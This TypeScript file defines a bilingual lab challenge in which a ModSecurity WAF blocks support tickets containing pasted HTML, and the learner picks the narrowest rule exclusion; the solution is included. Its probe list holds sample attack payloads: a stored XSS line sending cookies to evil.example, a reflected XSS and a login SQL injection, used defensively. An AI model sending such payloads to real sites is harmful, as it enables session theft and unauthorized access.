import { L, same, type LocalizedText } from '@techverse/i18n';
import { traceBuilder, type ChallengeDefinition, type StatePanel, type Trace } from '@techverse/lab-engine';
import { BROKEN_WAF, DEFAULT_THRESHOLD, inspect, queryString, WAF_DECISION, type HttpRequest, type WafConfig, type WafVerdict } from './edge';

/**
 * Challenge: a support portal for a website builder. Customers paste the HTML
 * that misbehaves on their site into a ticket. Yesterday the WAF was switched
 * from DetectionOnly to blocking, and every ticket with a pasted snippet now
 * gets 403. The fix is a narrow rule exclusion; everything broader lets a
 * real attack through as well.
 */

const HOST = 'support.example.com';
const CUSTOMER = '203.0.113.77';
const ATTACKER = '192.0.2.66';
const CONF = '/etc/nginx/modsec';
const EXCLUSIONS_FILE = `${CONF}/coreruleset/rules/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`;

interface Probe {
  id: string;
  who: 'customer' | 'attacker';
  request: HttpRequest;
  want: 'pass' | 'block';
  /** Status the application returns when the request reaches it. */
  ok: number;
  label: LocalizedText;
}

const PROBES: Probe[] = [
  {
    id: 'ticket-plain',
    who: 'customer',
    request: { method: 'POST', path: '/api/tickets', args: { subject: 'Invoice address is wrong', body: 'My December invoice shows our old street address.' } },
    want: 'pass',
    ok: 201,
    label: L('A ticket in plain text', 'Một ticket chỉ có chữ'),
  },
  {
    id: 'ticket-snippet',
    who: 'customer',
    request: { method: 'POST', path: '/api/tickets', args: { subject: 'Menu button does nothing on mobile', body: 'This is the button from my header block: <button onclick="toggleMenu()">Menu</button>' } },
    want: 'pass',
    ok: 201,
    label: L('A ticket with a pasted HTML snippet', 'Một ticket có dán đoạn HTML'),
  },
  {
    id: 'ticket-subject-xss',
    who: 'attacker',
    request: { method: 'POST', path: '/api/tickets', args: { subject: "<script>fetch('//evil.example/c?'+document.cookie)</script>", body: 'hello' } },
    want: 'block',
    ok: 201,
    label: L('Stored XSS in a ticket subject', 'XSS lưu trữ trong tiêu đề ticket'),
  },
  {
    id: 'search-xss',
    who: 'attacker',
    request: { method: 'GET', path: '/api/search', args: { q: '<img src=x onerror=alert(document.domain)>' } },
    want: 'block',
    ok: 200,
    label: L('Reflected XSS in search', 'XSS phản xạ trong ô tìm kiếm'),
  },
  {
    id: 'login-sqli',
    who: 'attacker',
    request: { method: 'POST', path: '/api/login', args: { email: "admin@example.com' OR '1'='1", password: 'x' } },
    want: 'block',
    ok: 401,
    label: L('SQL injection at login', 'SQL injection ở trang đăng nhập'),
  },
];

export type WafFix = 'detection-only' | 'raise-threshold' | 'remove-rules' | 'exclude-path' | 'exclude-body';

export function wafFor(fix?: string): WafConfig {
  switch (fix) {
    case 'detection-only':
      return { ...BROKEN_WAF, engine: 'DetectionOnly' };
    case 'raise-threshold':
      return { ...BROKEN_WAF, threshold: 20 };
    case 'remove-rules':
      return { ...BROKEN_WAF, exclusions: [{ ruleIds: [941100, 941160] }] };
    case 'exclude-path':
      return { ...BROKEN_WAF, exclusions: [{ ruleIds: [941100, 941160], path: '/api/tickets' }] };
    case 'exclude-body':
      return { ...BROKEN_WAF, exclusions: [{ ruleIds: [941100, 941160], path: '/api/tickets', target: 'ARGS:body' }] };
    default:
      return BROKEN_WAF;
  }
}

function line(request: HttpRequest): string {
  return request.method === 'GET' ? `GET ${request.path}?${queryString(request.args)}` : `POST ${request.path}`;
}

function scorePanel(verdict: WafVerdict, config: WafConfig): StatePanel {
  return {
    id: 'score',
    nodeId: 'waf',
    title: L('CRS anomaly scoring', 'Chấm điểm bất thường của CRS'),
    columns: ['rule', 'target', L('matched', 'khớp'), L('score', 'điểm')],
    rows: [
      ...verdict.matches.map((match) => [String(match.rule.id), match.target, match.data, `+${match.rule.score}`]),
      ...(verdict.matches.length === 0 ? [['—', '—', L('no rule matched', 'không rule nào khớp'), '0']] : []),
      [L('total', 'tổng'), `engine ${config.engine}`, L(`threshold ${config.threshold}`, `ngưỡng ${config.threshold}`), String(verdict.score)],
    ],
  };
}

function run(fix?: string): Trace {
  const config = wafFor(fix);
  const t = traceBuilder({
    id: fix ? `security-waf-${fix}` : 'security-waf-blocked',
    title: L('Support portal behind the WAF', 'Cổng hỗ trợ sau WAF'),
    nodes: [
      { id: 'customer', kind: 'client', label: L('Customer', 'Khách hàng'), caption: CUSTOMER, position: { x: 0, y: 0 } },
      { id: 'attacker', kind: 'user', label: L('Attacker', 'Kẻ tấn công'), caption: ATTACKER, position: { x: 0, y: 220 } },
      { id: 'waf', kind: 'firewall', label: L('WAF', 'WAF'), caption: 'nginx + ModSecurity + CRS', position: { x: 280, y: 110 } },
      { id: 'app', kind: 'server', label: L('Support API', 'Support API'), caption: 'support-api', position: { x: 560, y: 110 } },
    ],
    links: [
      { id: 'customer-waf', a: 'customer', b: 'waf', label: 'HTTPS' },
      { id: 'attacker-waf', a: 'attacker', b: 'waf', label: 'HTTPS' },
      { id: 'waf-app', a: 'waf', b: 'app', label: 'HTTP' },
    ],
  });
  const facts: Record<string, string | number | boolean> = {};
  for (const probe of PROBES) {
    const verdict = inspect(config, probe.request);
    const status = verdict.blocked ? 403 : probe.ok;
    const passed = !verdict.blocked;
    facts[probe.id] = passed ? 'pass' : 'block';
    facts[`${probe.id}-status`] = status;
    facts[`${probe.id}-score`] = verdict.score;
    t.phase(probe.label);
    t.hop(probe.who, 'waf', {
      duration: 16,
      title: same(line(probe.request)),
      detail: probe.request.method === 'POST' ? { en: `Body: ${queryString(probe.request.args)}`, vi: `Body: ${queryString(probe.request.args)}` } : L('Arguments in the query string.', 'Tham số nằm trong query string.'),
    });
    t.local('waf', {
      status: verdict.blocked ? 'error' : verdict.exceeded ? 'info' : 'success',
      title: L(`Anomaly score ${verdict.score}`, `Điểm bất thường ${verdict.score}`),
      detail: verdict.blocked ? WAF_DECISION.block : verdict.exceeded ? WAF_DECISION.detect : WAF_DECISION.pass,
      state: [scorePanel(verdict, config)],
    });
    if (passed) t.hop('waf', 'app', { duration: 1, title: same(line(probe.request)), detail: L('The request reaches the application.', 'Yêu cầu tới được ứng dụng.') });
    const reply = status === 403 ? '403 Forbidden' : status === 201 ? '201 Created' : status === 401 ? '401 Unauthorized' : '200 OK';
    if (passed) t.hop('app', 'waf', { duration: 1, title: same(reply), detail: L('The application answers.', 'Ứng dụng trả lời.') });
    t.hop('waf', probe.who, { duration: 16, title: same(reply), detail: verdict.blocked ? L('nginx returns its default 403 page.', 'nginx trả về trang 403 mặc định.') : L('Passed back to the client.', 'Được chuyển lại cho client.') });
  }
  const wrong = PROBES.filter((probe) => facts[probe.id] !== probe.want);
  const ok = wrong.length === 0;
  return t.build(
    {
      ok,
      code: ok ? 'tuned' : 'not-fixed',
      summary: {
        en: PROBES.map((probe) => `${probe.label.en}: ${facts[`${probe.id}-status`]}${facts[probe.id] === probe.want ? '' : ' ✗'}`).join(' · '),
        vi: PROBES.map((probe) => `${probe.label.vi}: ${facts[`${probe.id}-status`]}${facts[probe.id] === probe.want ? '' : ' ✗'}`).join(' · '),
      },
    },
    facts,
  );
}

// --- Diagnostics, computed from the WAF as it is configured now -------------------------

const probe = (id: string): Probe => {
  const found = PROBES.find((candidate) => candidate.id === id);
  if (!found) throw new Error(`unknown probe ${id}`);
  return found;
};

const NGINX_403 = ['<html>', '<head><title>403 Forbidden</title></head>', '<body>', '<center><h1>403 Forbidden</h1></center>', '<hr><center>nginx</center>', '</body>', '</html>'];

function curlTicket(): string {
  const snippet = probe('ticket-snippet');
  const verdict = inspect(BROKEN_WAF, snippet.request);
  const status = verdict.blocked ? 403 : snippet.ok;
  const head = status === 403 ? ['HTTP/1.1 403 Forbidden', 'Server: nginx', 'Content-Type: text/html', 'Content-Length: 146'] : [`HTTP/1.1 ${status} Created`, 'Content-Type: application/json'];
  return [`$ curl -si https://${HOST}/api/tickets --data-urlencode 'subject=${snippet.request.args.subject}' --data-urlencode 'body=${snippet.request.args.body}'`, ...head, '', ...(status === 403 ? NGINX_403 : ['{"id":4821,"status":"open"}'])].join('\n');
}

function logLines(probeId: string, uniqueId: string): string[] {
  const { request } = probe(probeId);
  const verdict = inspect(BROKEN_WAF, request);
  const tail = `[hostname "${HOST}"] [uri "${request.path}"] [unique_id "${uniqueId}"]`;
  const lines = verdict.matches.map((match) => {
    const how = match.rule.id === 941160 ? `Matched "Operator \`Rx' with parameter \`…' against variable \`${match.target}' (Value: \`${match.data}…' )"` : `detected ${match.rule.tag === 'attack-sqli' ? 'SQLi' : 'XSS'} using libinjection.`;
    return `ModSecurity: Warning. ${how} [id "${match.rule.id}"] [msg "${match.rule.msg}"] [data "Matched Data: ${match.data} found within ${match.target}"] [severity "2"] [tag "${match.rule.tag}"] ${tail}`;
  });
  if (verdict.blocked) {
    lines.push(
      `ModSecurity: Access denied with code 403 (phase 2). Matched "Operator \`Ge' with parameter \`${BROKEN_WAF.threshold}' against variable \`TX:BLOCKING_INBOUND_ANOMALY_SCORE' (Value: \`${verdict.score}' ) [id "949110"] [msg "Inbound Anomaly Score Exceeded (Total Score: ${verdict.score})"] ${tail}`,
    );
  }
  return lines;
}

function errorLog(): string {
  return [`$ grep ModSecurity /var/log/nginx/error.log | grep ${CUSTOMER} | tail -n 3`, ...logLines('ticket-snippet', '170331287455.120934').map((entry) => `2026/12/23 09:14:07 [error] 2117#2117: *88412 [client ${CUSTOMER}] ${entry}`)].join('\n');
}

function blocksByRule(): string {
  const counts = new Map<string, number>();
  for (const candidate of PROBES) {
    const verdict = inspect(BROKEN_WAF, candidate.request);
    if (!verdict.blocked) continue;
    for (const match of verdict.matches) {
      const key = `${candidate.request.path} ${match.target} ${match.rule.id}`;
      counts.set(key, (counts.get(key) ?? 0) + 1);
    }
  }
  const rows = [...counts.entries()].sort((a, b) => b[1] - a[1] || a[0].localeCompare(b[0])).map(([key, count]) => `${String(count).padStart(7)} ${key}`);
  return ['$ ./replay-probes.sh | modsec-summary --by uri,target,rule   # the five saved probe requests', '  count uri target rule', ...rows].join('\n');
}

function replay(): string {
  const rows = PROBES.map((candidate) => {
    const verdict = inspect(BROKEN_WAF, candidate.request);
    const status = verdict.blocked ? 403 : candidate.ok;
    return `${status}  score=${String(verdict.score).padEnd(2)}  ${candidate.who.padEnd(8)}  ${line(candidate.request)}  # ${candidate.id}`;
  });
  return ['$ ./replay-probes.sh', ...rows].join('\n');
}

function crsSetup(): string {
  return [
    `$ grep -E '^[^#]*(SecRuleEngine|paranoia_level|inbound_anomaly_score_threshold)' ${CONF}/modsecurity.conf ${CONF}/crs-setup.conf`,
    `${CONF}/modsecurity.conf:SecRuleEngine ${BROKEN_WAF.engine}`,
    `${CONF}/crs-setup.conf:    setvar:tx.blocking_paranoia_level=1"`,
    `${CONF}/crs-setup.conf:    setvar:tx.inbound_anomaly_score_threshold=${BROKEN_WAF.threshold},\\`,
  ].join('\n');
}

function exclusions(): string {
  const rules = BROKEN_WAF.exclusions;
  return [`$ grep -v '^#' ${EXCLUSIONS_FILE} | grep -v '^$'`, ...(rules.length === 0 ? ['(no output: the file contains only comments)'] : rules.map((rule) => `ctl:ruleRemoveById=${rule.ruleIds.join(',')}`))].join('\n');
}

const FEEDBACK: Record<WafFix, LocalizedText> = {
  'detection-only': L(
    'Tickets work again because nothing is blocked any more: the stored XSS, the reflected XSS and the SQL injection all reach the application too. DetectionOnly is how you tune a WAF before you switch it on, not how you fix a false positive.',
    'Ticket chạy lại vì không còn gì bị chặn nữa: XSS lưu trữ, XSS phản xạ và SQL injection cũng đều tới được ứng dụng. DetectionOnly là cách tinh chỉnh WAF trước khi bật chặn, không phải cách sửa một false positive.',
  ),
  'raise-threshold': L(
    'A threshold of 20 lets the snippet through, and every probe with it: each attack here scores 5 or 10, the same as the false positive. The threshold applies to every request on every path, so it cannot tell a pasted snippet from an attack.',
    'Ngưỡng 20 cho đoạn snippet đi qua, và mọi probe cũng qua theo: mỗi đòn tấn công ở đây được 5 hoặc 10 điểm, bằng đúng false positive. Ngưỡng áp cho mọi yêu cầu trên mọi đường dẫn, nên nó không phân biệt được một snippet được dán vào với một đòn tấn công.',
  ),
  'remove-rules': L(
    'With 941100 and 941160 removed everywhere, the WAF no longer detects XSS at all: the payloads in /api/search and in the ticket subject both go through. Only the SQL injection rule is left.',
    'Khi 941100 và 941160 bị gỡ ở mọi nơi, WAF không còn phát hiện XSS nữa: payload trong /api/search và trong tiêu đề ticket đều đi qua. Chỉ còn lại rule SQL injection.',
  ),
  'exclude-path': L(
    'Closer: search is protected again. But ctl:ruleRemoveById turns the XSS rules off for every argument of /api/tickets, so the script in the subject, a field that is never meant to hold HTML, goes through too.',
    'Gần đúng rồi: ô tìm kiếm đã được bảo vệ trở lại. Nhưng ctl:ruleRemoveById tắt các rule XSS cho mọi tham số của /api/tickets, nên đoạn script trong tiêu đề, một trường không bao giờ được phép chứa HTML, cũng đi qua.',
  ),
  'exclude-body': L(
    'The two XSS rules now skip exactly one target, ARGS:body on /api/tickets, which is meant to contain code. Every other argument on every path is inspected as before, so all three attacks are still blocked. The body is now protected only by the application, so it must render tickets as escaped text.',
    'Hai rule XSS giờ chỉ bỏ qua đúng một target, ARGS:body trên /api/tickets, nơi vốn để chứa mã. Mọi tham số khác trên mọi đường dẫn vẫn được kiểm tra như trước, nên cả ba đòn tấn công vẫn bị chặn. Body giờ chỉ còn ứng dụng bảo vệ, nên nó phải hiển thị ticket dưới dạng văn bản đã escape.',
  ),
};

export const wafFalsePositive: ChallengeDefinition = {
  brief: L(
    `Customers of a website builder open support tickets at \`${HOST}\`, and they usually paste the HTML that misbehaves on their site. The WAF in front, nginx with ModSecurity and the OWASP Core Rule Set, ran in \`DetectionOnly\` for a month. Yesterday it was switched to \`SecRuleEngine On\`. Since then, about a third of new tickets fail with 403, and the security team insists that the XSS and SQL injection probes in \`replay-probes.sh\` must stay blocked.`,
    `Khách hàng của một nền tảng dựng website mở ticket hỗ trợ tại \`${HOST}\`, và họ thường dán vào đoạn HTML đang chạy sai trên site của mình. WAF phía trước, nginx với ModSecurity và OWASP Core Rule Set, đã chạy ở \`DetectionOnly\` suốt một tháng. Hôm qua nó được chuyển sang \`SecRuleEngine On\`. Từ đó, khoảng một phần ba số ticket mới thất bại với 403, và nhóm bảo mật khẳng định các probe XSS và SQL injection trong \`replay-probes.sh\` phải tiếp tục bị chặn.`,
  ),
  objective: L('Tickets with pasted HTML are accepted, and all three attack probes are still blocked.', 'Ticket có dán HTML được chấp nhận, và cả ba probe tấn công vẫn bị chặn.'),
  symptom: () => run(),
  diagnostics: [
    { id: 'curl', label: L('Submit the failing ticket', 'Gửi lại ticket bị lỗi'), command: `curl -si https://${HOST}/api/tickets --data-urlencode …`, run: curlTicket },
    { id: 'error-log', label: L('ModSecurity entries for that customer', 'Các dòng ModSecurity của khách hàng đó'), command: `grep ModSecurity /var/log/nginx/error.log | grep ${CUSTOMER}`, run: errorLog },
    { id: 'replay', label: L('Replay the saved probes', 'Phát lại các probe đã lưu'), command: './replay-probes.sh', run: replay },
    { id: 'by-rule', label: L('Blocks by path, argument and rule', 'Số lần chặn theo đường dẫn, tham số và rule'), command: 'modsec-summary --by uri,target,rule', run: blocksByRule },
    { id: 'setup', label: L('Engine mode, paranoia level and threshold', 'Chế độ engine, paranoia level và ngưỡng'), command: `grep -E 'SecRuleEngine|paranoia_level|inbound_anomaly_score_threshold' ${CONF}/*.conf`, run: crsSetup },
    { id: 'exclusions', label: L('Rule exclusions in place', 'Các rule exclusion hiện có'), command: `grep -v '^#' ${EXCLUSIONS_FILE}`, run: exclusions },
  ],
  fixes: [
    { id: 'detection-only', label: L('Set `SecRuleEngine DetectionOnly` again', 'Đặt lại `SecRuleEngine DetectionOnly`') },
    { id: 'raise-threshold', label: L('Raise `tx.inbound_anomaly_score_threshold` from 5 to 20', 'Tăng `tx.inbound_anomaly_score_threshold` từ 5 lên 20') },
    { id: 'remove-rules', label: L('Add `SecRuleRemoveById 941100 941160` after the CRS include', 'Thêm `SecRuleRemoveById 941100 941160` sau dòng include CRS') },
    { id: 'exclude-path', label: L('For `/api/tickets`, add `ctl:ruleRemoveById=941100,941160`', 'Với `/api/tickets`, thêm `ctl:ruleRemoveById=941100,941160`') },
    { id: 'exclude-body', label: L('For `/api/tickets`, add `ctl:ruleRemoveTargetById=941100;ARGS:body` and the same for 941160', 'Với `/api/tickets`, thêm `ctl:ruleRemoveTargetById=941100;ARGS:body` và tương tự cho 941160') },
  ],
  attempt(fixId) {
    const trace = run(fixId);
    return { solved: trace.outcome.ok, trace, feedback: FEEDBACK[fixId as WafFix] ?? L('Nothing changed.', 'Không có gì thay đổi.') };
  },
  hints: [
    L('Read the ModSecurity log line for the blocked ticket. Which rules matched, and in which argument?', 'Đọc dòng log ModSecurity của ticket bị chặn. Những rule nào khớp, và trong tham số nào?'),
    L('Compare that with the attack probes. Do the attacks score differently from the false positive, or only appear in different places?', 'So sánh với các probe tấn công. Các đòn tấn công có điểm khác với false positive không, hay chỉ xuất hiện ở những chỗ khác?'),
    L('A rule exclusion can name a rule, a path and a single argument. Make it as narrow as the false positive.', 'Một rule exclusion có thể chỉ định một rule, một đường dẫn và một tham số duy nhất. Hãy làm nó hẹp đúng bằng false positive.'),
  ],
  solution: L(
    `The ticket body is supposed to contain HTML, and \`<button onclick="toggleMenu()">\` is, byte for byte, what an XSS payload looks like: rules 941100 and 941160 each add 5, the total of 10 reaches the threshold of ${DEFAULT_THRESHOLD}, and rule 949110 blocks it. The attacks score the same 5 or 10, so a higher threshold or \`DetectionOnly\` lets them through as well, and removing the rules globally leaves search unprotected. They differ from the false positive only in **where** they appear. The fix is the narrowest exclusion that covers it: in \`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf\`, \`SecRule REQUEST_URI "@beginsWith /api/tickets" "id:1000,phase:1,pass,nolog,ctl:ruleRemoveTargetById=941100;ARGS:body,ctl:ruleRemoveTargetById=941160;ARGS:body"\`. The ticket body is now protected only by the application, which must escape it when an agent views the ticket. That is the defence that matters anyway; the WAF is a second layer.`,
    `Body của ticket vốn để chứa HTML, và \`<button onclick="toggleMenu()">\` giống hệt, từng byte, một payload XSS: rule 941100 và 941160 mỗi rule cộng 5, tổng 10 chạm ngưỡng ${DEFAULT_THRESHOLD}, và rule 949110 chặn nó. Các đòn tấn công cũng được 5 hoặc 10 điểm, nên tăng ngưỡng hay \`DetectionOnly\` sẽ cho chúng đi qua theo, còn gỡ các rule trên toàn cục thì để ô tìm kiếm không được bảo vệ. Chúng chỉ khác false positive ở **chỗ** chúng xuất hiện. Cách sửa là exclusion hẹp nhất bao được nó: trong \`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf\`, \`SecRule REQUEST_URI "@beginsWith /api/tickets" "id:1000,phase:1,pass,nolog,ctl:ruleRemoveTargetById=941100;ARGS:body,ctl:ruleRemoveTargetById=941160;ARGS:body"\`. Body của ticket giờ chỉ còn ứng dụng bảo vệ, nên ứng dụng phải escape nó khi nhân viên hỗ trợ xem ticket. Dù sao đó cũng là lớp phòng thủ quan trọng nhất; WAF chỉ là lớp thứ hai.`,
  ),
};
